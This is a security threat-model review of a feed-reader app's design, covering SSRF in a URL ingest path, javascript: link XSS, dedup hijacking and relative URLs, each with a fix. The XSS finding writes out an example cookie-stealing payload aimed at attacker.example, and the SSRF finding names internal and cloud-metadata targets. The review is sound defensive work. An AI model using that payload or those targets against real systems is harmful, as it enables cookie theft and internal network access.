# Threat Model Review — documents-url-column
**Round 1 (cold review) · Iteration 1**

Verdict: **needs_revision**

---

## What I checked

1. Whether promoting `url` to a first-class column opens new SQL or HTML/JS injection surface.
2. Whether the dedup `OR Document.url == url` clause can be abused by a malicious feed.
3. Whether feed-supplied URLs are sanitized before storage.
4. Whether the frontend renders `doc.url` as a link without scheme validation (XSS via `javascript:`).
5. Whether the backfill `COALESCE` key order creates any trust asymmetry.
6. Whether SSRF guards cover all URL-ingest paths.

---

## Findings

### HIGH — `acquire_url` has no SSRF guard; the API ingest path is unprotected

**Where:** `src/hermione/ingest/acquire.py:32-47`, `src/hermione/api/routers/ingest.py:21-23`

The RSS adapter calls `_assert_public(url)` before fetching (rss.py:98). But `acquire_url` itself
(acquire.py:35) uses `httpx.AsyncClient(follow_redirects=True)` with no IP validation.

The API endpoint `POST /api/ingest/url` calls `create_pending_url_document(body.url)` then defers
`ingest_url_by_id`, which calls `process_url_document`, which calls `acquire_url` directly. There
is no `_assert_public` call anywhere in that chain. `IngestUrlRequest.url` is declared as plain
`str` with no scheme or host validation.

An attacker with local network access (or the user themselves, inadvertently) can submit
`http://192.168.1.1/admin` or use an open redirect on a public domain to reach internal services.
With `follow_redirects=True`, a redirect from a public host to `http://169.254.169.254/`
(cloud metadata endpoint) also works.

This is a pre-existing gap, but it's relevant here because the design promotes the URL to a
first-class indexed column and describes the ingest path as "already covered" — the spec audit
explicitly states "no security surface introduced," which is incorrect for this path.

**Fix:** Call `_assert_public(url)` inside `acquire_url`, or at minimum inside
`process_url_document` before the fetch. Since `_assert_public` already exists and is used in
four other call sites, the fix is a one-line import and call. Also change `IngestUrlRequest.url`
to Pydantic's `AnyHttpUrl` (or add a `http_url_validator`) so non-HTTP schemes are rejected
before the document row is even created.

---

### HIGH — Frontend renders `doc.url` as `<a href>` with no scheme validation; `javascript:` URLs execute

**Where:** `web/src/components/detail/ItemDetailPane.tsx:79-140` (current: `source_meta.url`; design: `doc.url`)

The current code:
```tsx
const sourceUrl =
  typeof doc.source_meta.url === "string" ? doc.source_meta.url : undefined;
```

After this change, `sourceUrl` will be `doc.url`, populated from whatever was stored in
`source_meta["url"]`, `source_meta["original_link"]`, or `source_meta["link"]`. None of those
keys are validated for scheme at any point in the ingest pipeline.

A malicious RSS feed can set `<link>javascript:fetch('http://attacker.example/'+document.cookie)</link>`.
feedparser returns this in `entry.link`. `acquire_rss_entry` stores it as `meta["original_link"]`
(rss.py:167). `_url_from_meta` picks it up. It gets written to `Document.url`. The frontend
renders it as:

```tsx
<a href={sourceUrl} target="_blank" rel="noreferrer">Open source</a>
```

`rel="noreferrer"` does not prevent `javascript:` execution. Clicking the link runs the script
in the page's origin. This is single-user, so the main harm is self-inflicted, but it's still a
content-injection vector from any feed the user subscribes to.

**Fix:** Before assigning `sourceUrl`, validate the scheme:
```tsx
const sourceUrl =
  typeof doc.url === "string" && /^https?:\/\//i.test(doc.url) ? doc.url : undefined;
```
Or equivalently in the backend: reject non-`http`/`https` URLs in `_url_from_meta`.

---

### MEDIUM — Dedup `OR Document.url == url` lets a malicious feed silently hijack an existing document's stream tags

**Where:** `src/hermione/streams/service.py:87-95` (proposed change adds `OR Document.url == url`)

The dedup query finds an existing document whose `url` column matches the feed item's URL and
returns its ID. The caller then tags that document with the stream's `(stream_id, external_id)`.
This is intentional for cross-stream dedup.

The trust assumption is: a URL delivered by a feed uniquely identifies the content the feed is
claiming to represent. A malicious (or misconfigured) feed can set its entry `link` to any URL —
including a URL the user already has in their library. The effect: the feed item is silently
deduplicated onto the user's existing document, and the existing document gets tagged as
belonging to the malicious feed's stream. On the next poll, the stream reprocesses it, which
calls `reprocess_document_from_stream`, overwriting the existing document's content with the
feed's version.

In a single-user personal app this won't leak data to a third party. But a hostile feed could
corrupt the user's existing document — replacing a carefully curated manual ingest with garbage
content — without any indication that this happened.

**Fix:** The design should note this assumption explicitly. The dedup-then-retag path should
at minimum check that the matched document's `stream_id` is NULL (i.e., it was manually ingested,
not already owned by a different stream) before allowing the tag transfer. If it's already owned
by another stream, log a warning and ingest as a new document rather than hijacking.

---

### MEDIUM — Backfill trusts `source_meta->>'link'` equally to `source_meta->>'url'`; `link` can be a relative URL

**Where:** migration (Phase 0), `_url_from_meta` helper

The COALESCE order is: `url` → `original_link` → `link`. The `link` key originates from
feedparser's `entry.link`, which can be a relative URL (e.g., `/articles/123`) if the feed
author omits the scheme. feedparser resolves relative links against the feed's base URL when it
can, but for some malformed feeds it returns the bare relative path.

Storing a relative path in `Document.url` passes the partial index and the dedup query. The
frontend then renders it as `<a href="/articles/123">`, which resolves against the Hermione
localhost origin — not the original feed host. Clicking it navigates to a Hermione API path,
which may 404 or (if the path happens to match an API route) trigger an unintended action.

The backfill runs once at migration time against all existing rows; there's no validation step.

**Fix:** In `_url_from_meta`, only accept values that start with `http://` or `https://`. Anything
else should return `None`. Apply the same guard in the migration backfill as a `WHERE` clause
condition:
```sql
update documents set url = COALESCE(...)
where COALESCE(...) like 'http://%' or COALESCE(...) like 'https://%'
```

---

### LOW — `link` key in dedup query only checks `source_meta["url"]` legacy path; `original_link` items in pre-migration rows are missed

**Where:** `src/hermione/streams/service.py:88-93`

The current dedup query checks `Document.source_meta["url"].as_string() == url` as the legacy
fallback. Pre-migration rows whose URL was stored under `original_link` (RSS fallback path) are
not matched by this clause. After migration, the `Document.url` column covers both (since
`_url_from_meta` checks both keys), but during the transition window between migration and
stream-service deployment, polls against those rows will create duplicate documents.

This is a short deployment-ordering window issue, not a persistent vulnerability. The design
acknowledges it implicitly but doesn't flag the window explicitly.

**Fix:** Note the deployment order constraint: apply the migration and deploy the new
stream-service code atomically (same release). Or widen the legacy fallback to also check
`source_meta["original_link"]` during the transition.

---

## What the spec audit got wrong

The spec audit (Security surface section) states: "No security surface. The `url` column is a
plain text field derived from user-supplied content that's already stored in `source_meta`. No
auth, PII, or injection vectors introduced."

This is incorrect on two counts:

1. The frontend change from `source_meta.url` to `doc.url` makes the URL a rendered `href`. The
   current code already does this, but the design's explicit goal of reading `doc.url` "first
   class" makes it the canonical surface — the right time to add the scheme guard is here.
2. The API ingest path (`POST /api/ingest/url`) lacks an SSRF guard. This is pre-existing, but
   the design touches that path (adds `url=url` to `create_pending_url_document`) without noting
   the gap.

---

## Trust assumptions named

| Assumption | Violated by |
|---|---|
| "Email is not a channel here — URLs come from feeds we trust" | Any feed the user subscribes to can inject `javascript:` links |
| "`acquire_url` is called from trusted contexts only" | API `POST /api/ingest/url` calls it without an SSRF guard |
| "URL equality is a safe dedup key across sources" | Malicious feed sets its `link` to a URL the user already has, hijacking the document |
| "`link` in source_meta is always an absolute URL" | Relative URLs pass through to the column and render against localhost |
